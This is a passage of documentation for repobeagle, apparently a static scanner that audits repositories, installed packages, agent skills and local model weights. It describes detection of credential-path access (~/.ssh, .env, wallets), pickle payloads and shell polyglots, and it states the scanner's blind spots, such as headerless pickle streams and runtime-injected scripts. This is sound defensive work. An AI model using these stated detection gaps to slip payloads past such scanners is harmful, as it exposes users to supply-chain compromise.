`--max-seconds N` is a hard analysis budget (after the tree is fetched): when it expires the scan still writes everything it has — the JSON/HTML/SBOM report and the badge — with `meta.complete: false`, a note naming the phases that were skipped or cut, and a **verdict floor of YELLOW**: a truncated scan can never look GREEN. The same applies per file: the regex parsers run under a per-file alarm (`BEAGLE_FILE_SECONDS`, default 10 s), so one pathological file is skipped and listed as a `Slow-file` finding instead of losing the report. `scan.yml` distinguishes a crash (no artifact) from an incomplete scan (artifact with `meta.complete: false` and a badge that reads e.g. `YELLOW (partial)`); exit code 1, not a traceback. The deadline is a wall-clock budget, so a report cut this way is partial by definition — the deterministic core (`normalize_findings()`/`report_fingerprint()`) only sees the findings that were produced.

The offline analysis is cached by content under `$XDG_CACHE_HOME/repobeagle/results/` (0600 files): the key hashes the tree content (the commit for git targets, a file-content digest for local directories), the ruleset, the **resolved image digest**, the docker/local mode, the `--since` scope and the tool version. A repeat scan of the same inputs is a `meta.cache: hit` and serves the raw findings without re-running the scanners; the profile, privacy mode and `--no-redact` are applied *after* the read, so `--strict` on a cached balanced scan re-filters instead of rescanning. `--no-cache` ignores the analysis cache (`meta.cache: disabled`); `--fresh` ignores both the analysis cache and the public/local index for a fresh live analysis; partial (`--max-seconds`) results are never stored, and a cache hit satisfies a budget immediately with the complete answer. Local-mode keys do not inspect a Docker image; policy digests are part of both the analysis key and the per-file fact cache context, so a policy change invalidates cached facts and never reuses an old decision. Decisions are always recomputed from raw cached findings; a cached analysis never authorizes an action by itself. A cache hit is byte-for-byte equivalent to a fresh scan from identical inputs (use `--fresh` to force a fresh timed run); host-side OSV/trust/`--verify-deps` stages are not cached and still run when enabled. The cache keeps the same raw snippets the report would show, locally and mode 0600 — nothing is published from it. Stale-cache risk is handled by keying the resolved image digest: a re-pulled tag misses.

**Startup, progress and persistent scanning.** Package and CLI imports are lazy so `--version` and cached scans avoid command-only dependencies. `scan --progress FILE` (or `--progress -` for stderr) writes newline-delimited JSON events (`start`, `fetched`, `analysis`, `decision`, `report`) and resets `FILE` at the start of each scan. `repobeagle scan-worker` is an opt-in persistent scanner over stdio: each newline-delimited request `{"id": ..., "target": ..., "args": [...], "env": {"BEAGLE_...": ...}, "timeout_seconds": ...}` runs in an isolated forked child of the warm parent, so policy files and environment overrides are read fresh per request and cannot leak between requests. Requests cannot pass output-writing flags (`--json`, `--html`, `--sbom`, `--progress`, `--keep`, `--release-assets`) or their abbreviations (`--j`, `--ht`, …), an option-like target (starting with `-`), or environment keys outside the non-privileged allowlist (`BEAGLE_NO_UPDATE_CHECK`, `BEAGLE_FAST`, `BEAGLE_SECRETS`, `BEAGLE_JOBS`, memory/header/archive/DB limits); policy, credential, endpoint, state-root, image and judge variables are never request-overridable. `repobeagle mcp --verdict-cache DIR --verdict-key FILE` signs read-only `evaluate` decisions (Ed25519, private 0600 files) and reuses one only after verifying the signature, exact subject digest, action, scope, scope digest, enforced status and expiry; policy is still resolved fresh on every request. Reuse also respects `decision.validity.not_after` (ISO timestamp or epoch seconds) even when the signed record TTL is later, and rejects malformed decision validity. `tools/bench_latency.py` measures cold/warm CLI and cached-scan latency, decision parity, policy invalidation and worker round-trip latency offline.

`repobeagle batch <targets-file>` runs the full scanner for every target in a listing (one git URL, `owner/repo` or local dir per line, `#` comments, JSON accepted) and writes one report per target plus a `batch.json` summary: per-target `verdict`/`counts`, bounded concurrency (`--jobs`, default 4), and the same code path as `scan`, so each report is identical to a sequential run minus timings. A target that cannot be scanned becomes `unknown` in the summary with its error tail; the batch continues. The exit code is the worst target verdict (0 GREEN, 1 YELLOW, 2 RED, 1 when only unknown). Inside one target, `scan --jobs N` (default 4) runs the four external scanners concurrently — they are independent subprocesses with separate output files, and results are assembled in a fixed tool order, so the report does not depend on completion order; `--jobs 1` is the sequential mode. Docker daemon contention is the practical limit for large batches.

`repobeagle org <owner>` enumerates a GitHub owner's repositories and scans each one through the normal pipeline. Use `BEAGLE_GITHUB_TOKEN` (or `GITHUB_TOKEN`) for private repos and higher rate limits; without a token only public repos are visible and the summary says so. `--local-root DIR` scans `DIR/<owner>/<repo>` instead of cloning, for hermetic/airgapped mirrors. The output ranks repos by verdict and then by severity-weighted findings (critical 8, high 4, medium 2, low 1), writes one report per repo plus `--json`/`--csv` summaries, and includes every enumerated repo: a repo whose default-branch SHA cannot be resolved or whose scan fails is `unknown` with the error and sorts last, never omitted. `--max-repos` caps enumeration and the cap is a visible note; `--jobs` parallelises scans.
- `--since previous-org.json` is the incremental mode: repos whose default-branch SHA is unchanged are not rescanned (`status: unchanged`), changed and new repos are scanned, and only findings added since the baseline are printed under `Deltas` and attached as `delta.added` in the JSON. Repos removed since the baseline are listed. The exit code is the worst verdict (0 GREEN, 1 YELLOW, 2 RED, 1 when only unknown).

`repobeagle audit --installed` answers "what am I actually exposed to?" by enumerating packages already on the machine: project/global npm `node_modules` metadata, `pip list --format=json` and `cargo metadata --no-deps` (or `--pip-json`/`--cargo-json` files, and `--npm-root`). It reads metadata and tool JSON only; it never imports or runs package code. `--ecosystem` limits the set, `--max-packages`/`--max-repos` cap the work and report the cap.
- Each installed `name@version` is queried against OSV's package API, so a vulnerable/known-bad installed package is named with its advisory ids even when the source repo no longer pins it. `--stale` also asks the npm/PyPI/crates registry for the latest release and marks installs that lag. `--no-osv` skips the vulnerability query (offline/privacy).
- Known source repositories are batch-scanned for context through the normal `scan` path (`--local-repo-root DIR` scans `DIR/<owner>/<repo>` for mirrors); repo scans are offline stages (`--no-osv --no-trust`) and use the analysis cache. `--no-scan` skips them. Every ecosystem/tool failure (pip missing, registry down, OSV unreachable) degrades to a note; the audit never silently drops a package.
- Exit code: 2 when any installed package has a vulnerability or a scanned repo is RED, 1 for YELLOW/unknown, 0 for a clean environment; `--json` carries per-package `vulnerabilities`, `stale/latest_version` and `repo_scan`, plus notes and the caps. This is a point-in-time report of installed state, not a signed scan of a commit.

### Skills firewall: installed skills and index

`repobeagle audit --skills` (alias `repobeagle audit-skills`) audits agent skills already installed on the machine: every tree containing `SKILL.md` or `skill.md`. It is a static scan per skill and never executes skill code. Discovery looks under `--root` (default `.`) for project roots `.claude/skills`, `.agents/skills`, `.cursor/skills`, `.codex/skills`, `.gemini/skills`, `.openclaw/skills` and `.omp/skills`, plus user roots `~/.claude/skills`, `~/.agents/skills`, `~/.cursor/skills`, `~/.codex/skills`, `~/.gemini/skills`, `~/.openclaw/skills`, `~/.omp/skills` and `~/.config/opencode/skills` unless `--no-home`. Each skill is scanned in consumer mode with the cache disabled (`--consumer --no-cache`), so the skill's own `.repobeagleignore` and `.repobeagle.yml` cannot suppress or downgrade findings.

- `--skills-root DIR` (repeatable) scans only those roots and overrides discovery; a missing explicit `DIR` exits 2. Discovery is bounded and recursive (depth 6): a directory containing `SKILL.md`/`skill.md` is a skill and is not descended into; a skill directory named `build`/`dist`/`target` is still found; symlinked directories are never descended into (a symlinked directory that itself holds a regular `SKILL.md` is still a skill); a symlinked `SKILL.md` is not followed. A skill under a skipped directory (e.g. `dist/x/SKILL.md`) is still found by a bounded 2000-entry search that skips only `.git` and fails closed (symlinked `SKILL.md`, unreadable directory, or hitting the limit marks discovery incomplete). `--max-skills N` caps enumerated skills (default 100). Incomplete discovery (depth cap, unreadable directory, symlinked `SKILL.md`, `--max-skills` truncation) is recorded in `notes` and `meta.discovery_incomplete` and floors the overall verdict at YELLOW. `--max-skill-bytes N` (default 512 MiB) and `--max-skill-files N` (default 20000) bound each skill tree: preflight counts every regular file under the skill except `.git/` (including `node_modules`, `venv`, `.venv`, `.tox`, `__pycache__`, `.mypy_cache` and build dirs), and the skill digest covers the same set. An oversized tree is not digested or scanned and is reported `verdict: "unknown"`, `skipped: true` with a `reason` and bounded stats (fail closed). `--jobs N` sets skill scan concurrency (default 2), `--max-seconds S` sets the per-skill scan budget, `--json FILE` writes the result, and `--no-color` disables colour. Skill audits always run the static local scan (`--fast --no-docker --no-osv --no-trust`); `--no-docker`/`--fast` are accepted for parity with `scan`.
- A scan that could not inspect all of a skill's content is incomplete, not clean: `meta.complete` false, or oversize/unreadable files inside the skill tree (`meta.coverage.skill_skipped.oversize`/`unreadable`), or skill-payload scan gaps (e.g. the `node_modules` text budget, symlinks inside the skill tree, an unreadable or magic-mismatched file) mark the skill `incomplete: true` with a `reason` and floor its verdict at YELLOW. Within a skill tree, `venv`/`.venv`/`.tox`/`__pycache__`/`.mypy_cache` and `node_modules` files are scanned and hashed by the normal rules (not only the skill-specific checks), and `node_modules` content (including nested `node_modules`) is covered by the skill digest, the analysis-cache key and the per-file fact-cache context. A file inside the skill tree that cannot be read as text (NUL bytes, oversize, unknown binary type) is recorded as a skill gap, not silently skipped; media/weight extensions are exempt only when their magic bytes match, and a weight-like file that decodes as text is scanned by the text rules. Symlinks inside a skill tree are never followed: each one is recorded as a skill gap, and the link path plus its target are hashed by the skill digest, the local pin and the analysis/fact cache keys; git-sourced skills record symlink modes (`120000`) from `git ls-tree`, and any archive member inside a skill that was not extracted (symlink, duplicate, unsafe path, oversize, encrypted, truncated extraction, or a full skip list, including inside nested archives) marks the scan incomplete. Media/weight-prefixed binaries that cannot be read as text are scanned through a bounded NUL-stripped lossy decode (first 256 KiB, run through the pattern, exfiltration and skill rules; anything past the bound becomes a skill gap, so large real media inside a skill makes it incomplete/YELLOW). A ZIP container appended to a non-weight file is always a skill gap; a ZIP-based weight container is a gap when it carries a payload member (script/binary/archive extensions) or has a malformed central directory, so a valid header cannot hide a shell polyglot or an appended payload. A Git LFS pointer inside a skill is a skill gap (the clone keeps pointers, not content; weight pointers replaced by header materialization are recorded before replacement and flagged too), and a git submodule inside a skill is a skill gap (not inspected). Full git scans restore non-binary files under skill trees that sparse-checkout excluded because a parent directory name ended in a binary/archive extension (bounded to 1000 files, 50 MiB and 60 s; anything beyond or failed is recorded as unmaterialized and marks the scan incomplete; skill roots come from the tree listing, so a skill whose `SKILL.md` was excluded or is a symlink is still reported incomplete, though the `skill-*` rules need an on-disk `SKILL.md` to run). `scan` also marks the scan incomplete when a skill exists under a skipped directory (e.g. `node_modules/x/SKILL.md`, `.venv/x/SKILL.md`, `dist/node_modules/x/SKILL.md`) — the search under skipped directories is bounded at 200000 entries and an exhausted or unreadable search also marks the scan incomplete — or when a requested skill selector is unresolved; `--since` treats type changes (`T`) as changed files, checks out changed paths with literal pathspecs and records any path missing on disk as unmaterialized (incomplete when under a skill). `.git/` inside a skill is excluded from the digest and preflight and is not scanned for local directories; an archive target containing a skill with a `.git` directory marks the scan incomplete (distributed archives have no need for it), and a scan whose git skill files could not be materialized is not stored in the analysis cache.
- Digest state detects changes between runs: `--state FILE` selects the state file (default user cache `~/.cache/repobeagle/skills-audit.json`) and `--no-state` neither reads nor writes it. Each skill reports `changed`, `new`, `regression` (a changed skill whose verdict worsened, e.g. GREEN→YELLOW or GREEN→RED), `previous_digest` and `previous_verdict`. Skipped/errored skills are excluded from state updates and regression ranking. A non-UTF-8 file name cannot abort the audit (paths are encoded with `os.fsencode`), and a per-skill failure becomes an `error` entry.
- Exit codes: 0 GREEN, 1 YELLOW, 2 RED (and 2 for invalid input such as a missing `--skills-root`). Fail closed: any skipped/unknown skill, incomplete discovery or incomplete skill scan makes the overall verdict YELLOW (exit 1) when no known skill is RED. `--json` emits `kind: "audit-skills"`, `verdict`, `counts` (including `skipped`/`unknown`), `notes`, `meta` (including `max_skill_bytes`/`max_skill_files`, `discovery_incomplete`) and `skills[]`, where each skill carries `name`, `path`, `root` (the discovery root), `digest` (null when skipped), `verdict`, `counts`, `findings`, `changed`, `new`, `regression`, `previous_digest`, `previous_verdict`, and when applicable `skipped`, `incomplete`, `reason` or `error`. The rules are listed under [skills firewall rules](FEATURES.md#skills-firewall-rules-and-commands).

`repobeagle index --skills` builds a SHA-pinned skills index from skills.sh URLs (`https://skills.sh/<owner>/<repo>[/<skill>]`, `https://skills.sh/site/<host>/<skill>`) or local skill directories. GitHub sources are pinned to the commit SHA, local directories to a content digest covering every regular file except `.git/` (including `node_modules`), and URL sources to the report's `meta.artifact_digest` (an unstable meta-hash is never used as a pin). Stored reports are reused only when they are validated (path inside the output tree, filename `@sha` equals `meta.index.sha`, slug/kind/selector consistent, `meta.index.version`/ruleset/ruleset version/profile match, `meta.complete` true); URL entries are never skipped before scanning, and a GitHub entry whose `ls-remote` fails is not reused. Incomplete reports are still published with `complete: false` (and a visible `(incomplete)` marker in the HTML), so a partial RED scan never disappears from the index, but they are never reused as current. `--rebuild` and `--repos FILE` behave as on the repository index. Outputs live under `<out>/skills/` (default `--out public`): `index.json` is the feed (`entry`, `slug`, `selector`, `kind`, `target`, `sha`, `digest`, `verdict`, `complete`, `counts`, `findings_count`, `rules`, `report`, `signed`, `scanned_at`), `index.html` is a static table, and `results/<owner>/<name>@<sha>.json` holds the reports. `--sign` signs reports with Sigstore/cosign (keyless under GitHub OIDC, or `--key FILE` private key; the public key is derived with `cosign public-key` for verification), `--profile` selects the scan profile (default `balanced`), `--privacy-only` is rejected, `--jobs N` sets parallelism (default 4), `--cap N` caps entries (default 1000, 0 = no cap), `--json FILE` writes the run summary, `--timeout S` sets the per-scan timeout; `--no-docker` runs the local scanner (otherwise the pinned Docker image is used when available), and `--no-osv`/`--no-trust` are accepted for parity (skill scans always run the static scan without OSV or trust lookups). Each scan runs with `--consumer --no-cache`, so the skill's own ignore/config files cannot suppress or downgrade findings (target `hosts` in `.repobeagle.yml` are ignored too). It exits 0 when at least one entry was scanned or reused, 1 when every entry failed or nothing was published. `scan` and `run --dry-run -- npx skills add <source>` continue to resolve skills.sh and skills CLI sources; the skills firewall adds installed-skill auditing, the public skills index and the IOC rules.

### Artifact firewall: local weights, gate and verdict feed

`repobeagle audit --weights` inventories local model weights without loading or executing them. Default roots: Hugging Face (`$HF_HUB_CACHE`, `$HF_HOME/hub`, `~/.cache/huggingface/hub`), Ollama (`$OLLAMA_MODELS`, `~/.ollama/models`), LM Studio (`~/.lmstudio/models`, `~/.cache/lm-studio/models`) and llama.cpp (`$LLAMA_CACHE`, `~/.cache/llama.cpp`); `--weights-root DIR` (repeatable) adds roots and `--no-default-roots` skips the defaults. A missing default root is normal; a missing explicit root makes the audit incomplete. One observation is recorded per Hugging Face snapshot directory, per Ollama manifest/blob group, per model directory containing weight files, and per loose weight file.

- **Trust model.** A local digest proves identity, not safety. Clean, complete weights with no trusted evidence are YELLOW / INSUFFICIENT (`no_trusted_evidence`). `--verify-source` (online, explicit) resolves the Hugging Face snapshot at its commit and compares every file digest; a full match records `publisher_match` evidence and can yield GREEN / ALLOW, while a mismatch is RED and records `publisher_match` BLOCK evidence. No network call is made without `--verify-source`.
- **Coverage and fail-closed rules.** Files are hashed with `O_NOFOLLOW` and `fstat` before/after; a file that changes while hashing, a Git LFS pointer, a sparse file, a symlink escaping the root, an unreadable file/directory, or a cap hit (`--max-weight-files`, `--max-weight-bytes`) makes the observation incomplete (YELLOW / INSUFFICIENT). Safetensors headers and sampled payloads (`inspect_safetensors_structure`, `inspect_safetensors_payload`) and GGUF headers/structure (`inspect_gguf_structure`: tensor count, ggml block sizes, aligned data start, bounds, overlap, trailing bytes) are inspected; ONNX/Keras/HDF5 use their bounded inspectors where available and otherwise report `structure_not_inspected`. ONNX external data is resolved next to the model's logical path (the snapshot or symlink location), not next to a symlink target; a missing logical file is a gap even when a same-named file exists in the resolved blob directory. Payload scanning is **sampled** (`BEAGLE_MODEL_PAYLOAD_MAX_BYTES`, default 8 MiB per file; pickle candidates parse a 64 KiB window and resume past long strings with bounded extra reads): ordinary sampling limits are recorded under `coverage.payload_limits`, while exhausted validation/decompression/pickle budgets, a truncated pickle window and partial sparse payloads remain `payload_incomplete` gaps. A file larger than the scan budget cannot be fully inspected; ALLOW still requires trusted evidence (publisher match, signed feed or receipt). Binary pickle candidates are anchored on a protocol-2..5 header (`\x80\x02`–`\x80\x05`); a headerless pickle stream is not detected by this anchor. Shard maps (`*.safetensors.index.json`, `-NNNNN-of-NNNNN.gguf`, `split.count`/`split.no`) must be complete; missing or unexpected shards are gaps. Custom code (`*.py`, `auto_map`) is YELLOW / REVIEW; an unknown large file in a model directory (including large raw ONNX external data, which is not structurally inspected) is `uninspected_file` / REVIEW; payload/header/template findings and trailing executable bytes are RED / BLOCK.
- **Change tracking.** Observations are mirrored into the local inventory (`observations`, `observation_members`) with `new` / `unchanged` / `changed` / `missing` state; `changed` stays visible until the digest is approved (`inventory approve KIND LOCATOR [--digest D]`, `verify-weight --pin`, receipt, feed or managed approval) and survives a `missing` transition. Vanished weight locators under scanned roots are marked `missing`. `audit --installed --track` digests installed package trees (npm package dir, pip dist-info `RECORD`, cargo manifest dir excluding `target/`/`.git/`, ignoring `__pycache__`/`*.pyc`); `audit --skills` mirrors skills into the same table; `inventory observations [--kind] [--change-state] [--outcome] [--redacted]` lists them; `status` shows counts and only `changed`, `missing`-after-approval or `BLOCK` rows affect its exit; `recheck`/`local-watch` add an `observations` section (cheap stat compare by default, `--rehash-observations` rehashes) and never demote artifacts for a missing intelligence snapshot.
- **Exit codes.** `audit --weights` (and `--all-local`): 0 GREEN, 1 YELLOW, 2 RED. `--json FILE` writes `{"schema": "repobeagle-weight-audit", "schema_version": 1, "verdict", "counts", "roots", "observations", "notes"}`.

`repobeagle verify-weight PATH` is the offline loader gate a runtime can call before loading a weight file or model directory: exit 0 ALLOW, 1 REVIEW, 2 BLOCK, 3 INSUFFICIENT, 4 operational error. It hashes/inspects the target, then checks (in order) revocations and BLOCK evidence for the set and every member digest, expected identity (`--expect-digest`, `--expect-repo`, `--expect-commit`), inspection findings, incomplete coverage, custom code (REVIEW unless `--no-remote-code` resolves that one cause), and trusted evidence: a fresh signed feed entry (`--feed FILE --feed-key FILE`) or an authorized receipt verified offline (`--receipt FILE --trust FILE [--bundle FILE]`, `expected_action="load"` and the exact digest), `publisher_match` evidence (does not clear a `changed` digest without a pin; a feed ALLOW for a directory requires every weight member to be covered), a managed `get --action load` approval, or an operator pin (`--pin`, ALLOW only with `--allow-pinned` or other evidence; a pin never overrides BLOCK and is not recorded when the read-only check is BLOCK). `--feed-min-sequence N` rejects an older feed sequence (rollback protection). The inventory is opened read-only; a missing database means no managed state, while a corrupt or newer-schema database is an operational error (exit 4). `--allow-stat-cache` reuses a stored digest only when `(dev, ino, size, mtime_ns, ctime_ns)` match. The JSON result carries `outcome`, `state`, `hold`, `reasons`, `digest`, `digest_source`, `basis`, `verdict`, `change_state`, `locator` and `files`. The gate cannot stop a file changing after the check: loaders should compare the returned file identities with the descriptor they load or use a read-only mount.

`repobeagle index --weights-feed --feed-key FILE --out DIR` builds the signed per-digest verdict feed at `<out>/weights/v1/verdicts.json` from the index reports (Hugging Face model entries resolved at their scanned commit; `coverage: "header"`), with `--feed-days N` (default 30) and `--feed-sequence N`. Entries are signed with Ed25519 over canonical JSON and verified locally by `verify-weight --feed`; expired or missing-expiry feeds stop authorizing ALLOW entries while revocations stay effective, and `--feed-min-sequence N` rejects an older sequence. Existing index files are not changed.

`repobeagle gate <entries-file>` scans every entry a directory lists — MCP registry, agent-skill catalog, awesome-list — and emits a per-entry verdict for the directory's CI. The file is one `owner/repo`, git URL or local path per line (`#` comments; JSON list or `{"entries": [...]}` also accepted, duplicates collapse). Each entry uses the metadata-only `head` path (GitHub contents API or a local dir; no clone, no scanners, no repo code) and shares its per-slug cache (`BEAGLE_HEAD_CACHE_TTL`, `--no-cache` bypasses; `--jobs N` parallelises fetches; results stay in listing order). An entry that cannot be fetched is `unknown` with the reason — **never GREEN** — and the JSON/markdown output says so. The gate fails (exit 1) only on an entry that is RED now and was not RED in `--baseline` (a previous gate JSON; without one, every RED is new); `--report-only` never fails. `--json` and `--markdown` produce the artifact and job summary; a reusable `.github/workflows/gate.yml` runs the same command from a pinned tools ref with no image or secrets.
Exit code: 0 = GREEN, 1 = YELLOW, 2 = RED. Colour turns off when output isn't a terminal or `NO_COLOR` is set.

`repobeagle map <target>` answers a different question: not "is it safe?" but "what can it touch?". It lists remote hosts, secret paths (`~/.ssh`, `.env`, wallet and cloud credential files), subprocesses, environment variables, client storage, install hooks and permission scopes, each with the first `file:line`. It is computed by the same offline scan (`meta.capabilities` in `--json`), can render an existing report with `--report r.json`, and never executes repository code; `--network` additionally runs OSV and GitHub trust lookups. This is the view to read before running something in your own shell, and the one to diff between two versions — `--ref <rev>` scans a pinned branch/tag/sha for that comparison.

Noise is classified, not hidden in the JSON: every `meta.capabilities` entry carries `doc` (documentation file or `docs/`) and `test` (`tests/`, `fixtures/`, `spec/`, …), and the human view collapses those into an "N docs/test" count unless you pass `--all`. Entries also carry `verified` and `source: "static"`; a syscall trace (T6) passes its evidence to the same collector and flips matching entries to `verified: true, source: "trace"`, adding capabilities static analysis missed with `file: "(trace)"`. The report's `Capabilities:` summary counts only code entries and says how many doc/test ones were hidden.

The capability graph records operations, not mere references: a URL literal or a credential path in a string does not create a `contacts` or `reads` edge unless a recognized call or command operates on it. Comments and string literals are excluded from call matching, while strings still supply paths, hosts and import specifiers. Lua/Luau imports resolve local modules, including dotted `require("lib.updates")` and static `require(script.Parent.foo)`; missing or ambiguous targets stay explicitly unresolved. Known host calls (`tern.process.*`, `tern.fs.*`, `tern.kv.*`) are modeled as capabilities, and unknown `tern.*` calls are recorded as an `unmodeled_lua_host` gap rather than silently treated as clean.

```json
{"network": [{"value": "api.stripe.com", "file": "src/pay.js", "line": 12, "count": 2,
              "doc": false, "test": false, "verified": false, "source": "static"}]}
```

`repobeagle web <url>` runs the same privacy rules against a live page instead of a repository: it fetches once (no JavaScript, no crawling, 2 MB cap), treats the page's own host as first-party, and reports the third-party hosts, trackers, cookies, PII in URLs/forms, framing and permission delegation it sees. `--assets N` also fetches up to N same-origin scripts/stylesheets so inline-ESM imports and CSS `@import`/`url()` are inspected. The report is marked `meta.mode = "web (fetched once, no JS executed)"`, `meta.url` and `meta.fetched`; `file://` works, which is how the test suite covers it offline.

Behaviour and limits, explicitly:

- **Redirects** are followed by the HTTP client (bounded by `--timeout`); `meta.fetched.final_url` and `redirected` record where the request landed and a note says it moved. `meta.url` stays the URL you asked for. **robots.txt is not consulted**: the audit makes one GET, it is not a crawler.
- **Size cap** is 2 MB per document (page and each asset). A larger page is cut and flagged (`meta.fetched.truncated`, with a note), so a huge page cannot dominate runtime.
- **`--assets` failures** (404, TLS error, timeout) are notes, never fatal: `meta.fetched.asset_failures` counts them and the page verdict is computed from what was fetched. Same-origin assets only, unless the page is `file://`.
- **Privacy-only by design**: web mode uses `--privacy-only`, so non-privacy findings are filtered out; a single page has no install hooks or dependencies, and the question here is "who does it talk to?". The scanners still run on the page bytes (nothing is installed or executed).
- **Not covered**: JavaScript is never executed, so tags, cookies and consent managers injected at runtime are invisible; there is no crawling (one page, at most N assets), pages behind auth or a SPA shell under-report, and the first-party inference trusts the page host (and a synthetic `CNAME` in the temp tree).

Reports also state their own blind spot: `meta.coverage` records the source bytes covered by language-aware rules (Lua and Luau `.lua`/`.luau`, CSS, C/C++ `.c`/`.h`/`.cc`/`.cpp`/`.cxx`/`.hpp`/`.hh`, CUDA `.cu`/`.cuh` and Blood `.blood` are inspected; the bundled semgrep memory-safety rules such as `c-gets` target the `c` language only), files scanned, why the rest was not read (archive, binary, oversize, unreadable), the top unscanned extensions with no language rules, and `languages` with `inspected`, `no_rules` and `not_read` buckets (an Elixir or Zig repository shows up under `no_rules`; a Python file skipped for size or binary content is `not_read`, not `no_rules`). Archives, compiled binaries, model weights and binary media (images, audio/video, fonts, PDFs) are not source text: they are reported as skipped and excluded from the source-byte denominator, so screenshots do not make a fully inspected repository look unscanned. The printed report shows the same as a `Coverage:` line, including `no language rules for: …`, and `coverage-low` (severity `low`) fires when under 60% of source bytes were covered on a repository with at least 20 files. Decision, deliberately: `coverage-low` does **not** raise the balanced or relaxed verdict (a `low` finding leaves them GREEN), but `--strict` turns that YELLOW — the field is still the first thing to read before trusting a GREEN. A GREEN verdict over files nobody parsed is not evidence of safety.

`--ref <branch|tag|sha>` pins a scan to an exact object instead of the default branch and records `meta.ref` plus the resolved 40-character `meta.commit` (annotated tags are peeled to their commit), so a report is comparable with a later re-scan of the same commit. It applies to git URLs (including `file://` mirrors, which are useful for hermetic tests); a local directory is copied as-is and `meta.commit` stays null. `--since <rev>` needs a git URL too (see below), and `map --ref` mirrors the flag; `web` audits a single URL and has no ref. (Bumping the image digest also changes the toolchain, which `meta.tools` records.)

`--since <rev>` narrows the scan to the files a diff touched (`git diff --name-status --diff-filter=AMRD`, so modifications, additions, renames (followed to the new path) and deletions are all accounted for), plus root manifests and `.repobeagleignore` for context, and materializes only those paths — a PR-sized change is scanned in seconds instead of the whole tree. `meta.scope` records `changed_files`, `renamed_files`, `deleted_files`, `listed_files` and `checked_out`, and the report prints a `scope:` line. **This is a diff verdict, not a full-repo verdict**, and every downstream surface says so: the badge JSON carries `scope: {mode: "changed", since, changed_files}`, the MCP `scan_repo` payload carries the same `scope` object (and accepts `ref`/`since`), and the reusable workflow's commit status is suffixed `[diff since <rev>]`. The reusable workflow takes `scan-ref` and `changed-since` inputs for exactly this (see [Badge your repo](#badge-your-repo)); it switches to scanning the repository URL when either is set, because `--ref`/`--since` need a git URL.

Performance note versus a full scan, measured on this machine with `--no-osv --no-trust` so only clone and scanners count (2026-11-26, image v1.162.0): `psf/requests@v2.32.3` full scan 7.1 s (82/131 files scanned) vs `--since v2.32.2` 8.1 s (5/5 files, 3 changed, 5 materialized of 131 listed) — at that size the fixed clone/diff cost dominates. `django/django@5.1` full scan 90.0 s (4003/6791 files scanned) vs a one-commit diff (`--since 8baab82f…`) 5.6 s (3/3 files, 3 materialized of 6815 listed): the saving is proportional to the files actually examined, so a PR-sized diff is ~16× faster while a whole-release diff (1127 changed files, 674 s in the same run) is not.

Findings whose fix is mechanical carry a `remediation` field and a `fix:` line in the report (and a Fix column in the Markdown export, and `properties.remediation` in SARIF). It is one deterministic next action, not a suggestion: pin the action to a SHA, add the cookie flags, use `pull_request`, run `npm ci --ignore-scripts`, or review what the rule flagged. Rules with no obvious single fix deliberately carry none.

The policy is explicit and test-enforced: `REMEDIATION` maps rule prefixes to one line of advice, and `NO_REMEDIATION` maps rules where no single action is right to a reason (for example `consent-manager` is a positive signal, `external-endpoint` is inventory). `remediation_audit()` groups every fixture finding under fixed / documented-none / mixed (a rule family with informational and actionable variants such as `privacy-doc: privacy policy present` vs `privacy-doc: no privacy policy file`) and `tests/test_remediation.py` fails on any rule with neither, so adding a rule without deciding its advice fails CI. Wording rule: advice must be concrete, short, and either state an alternative or describe what to read when it could be wrong for a legitimate use — it never claims a defect for an inventory finding. Scanner-native findings are covered by class (`Hardcoded secret` → rotate and ignore the file, `Bandit <code>` → fix the call site, `GuardDog` → review and pin the package, `semgrep` → apply what the rule message describes), while the scanner's own rule documentation stays the authority.

OSV normally queries osv.dev, which makes two scans of the same commit differ by the day. `repobeagle db --update <dir>` downloads osv-scanner's offline vulnerability databases for the ecosystems detected in that directory (per-ecosystem zips, `$XDG_CACHE_HOME/osv-scalibr/<ecosystem>/all.zip`, tens of MB each), and `scan --offline-vulnerabilities` uses them with no network call. `repobeagle db` alone prints the status without touching the network.

Deterministic vulnerability mode, end to end:

1. `repobeagle db --update <dir>` on a machine with network (explicit, one-off; the CI nightly job does this weekly and caches the result). What it fetches: only the ecosystems osv-scanner finds in that directory (PyPI in `tests/fixtures/control-vuln`, npm/crates/Go/... elsewhere) — not an NVD-wide mirror, and nothing for ecosystems absent from the target.
2. `repobeagle scan <target> --offline-vulnerabilities` then reads those zips offline. The report records `meta.osv_db{path, updated, age_days, stale, max_age_days, bytes, ecosystems[{ecosystem, bytes, corrupt}]}`; the same database and commit produce the same vulnerability findings, so re-running the pinned image and diffing is meaningful.
3. `verify` warns when a report used a database older than the policy (default 30 days, `BEAGLE_DB_MAX_AGE_DAYS`) or none at all, and `db`/scan flag a truncating or corrupt zip (a zip-directory probe, not a full read) instead of silently returning no vulnerabilities.

CI uses the same mode: the nightly job refreshes and caches the PyPI database (keyed by ISO week), and the PR `ci` job restores that cache and runs `scan tests/fixtures/control-vuln --offline-vulnerabilities`, asserting the database it used. Limits: a stale database misses new advisories (hence the warning), the download is explicit network, and without a database the scan reports no vulnerability findings and says so in the notes.

When the advisory lists fixed versions — explicit OSV `affected[].ranges[].events[].fixed` events — each OSV finding carries `fixed_in` (sorted) and a `remediation` such as "upgrade lodash to 4.17.21"; only explicit `fixed` events are trusted. If an advisory has none, the finding says so explicitly (`fixed_note: "no fixed version listed by OSV"`) and performs at most one cached registry lookup to report the package's latest published version (`latest_version`), capped per scan (`BEAGLE_FIX_LOOKUPS`, default 20) and cached under the registry cache. No extra network is used when OSV already lists a fixed version.

OSV findings also answer *why* the package is in the tree: when the lockfile carries dependency edges (`package-lock.json` v2/v3, pip-compile `# via` comments), each finding gains `dependency_path` (`app → left-pad → trim`), `dependency_depth` (`1` for a direct dependency) and `dependency_source` (the manifest). The human report prints `via: …` under the finding. When the lockfile has no edges — Cargo.lock (a sparse index), plain `requirements.txt` without `# via` — the scanner falls back to the manifest's direct dependencies for depth 1 and records `dependency_note` for the rest instead of guessing their depth. No network is involved: the graph is read from the same text files as the SBOM.

### Use from an AI agent (MCP)

`repobeagle mcp` runs a Model Context Protocol server over stdio, so an agent can check a repository before it clones or installs it. Tools: `scan_repo` (URL or directory, profile, privacy-only, network on/off, `timeout_seconds`), `verify_badge` (signature + freshness) and `explain_report` (threshold arithmetic of a stored report). JSON-RPC 2.0, one message per line, logs to stderr only, and it still never executes repository code. Reports are kept under `$XDG_CACHE_HOME/repobeagle/mcp` (20 most recent, pruned) so a client can read the full JSON, and the wire schemas are exercised by the official MCP Python SDK in `tests/test_mcp_interop.py`.

```json
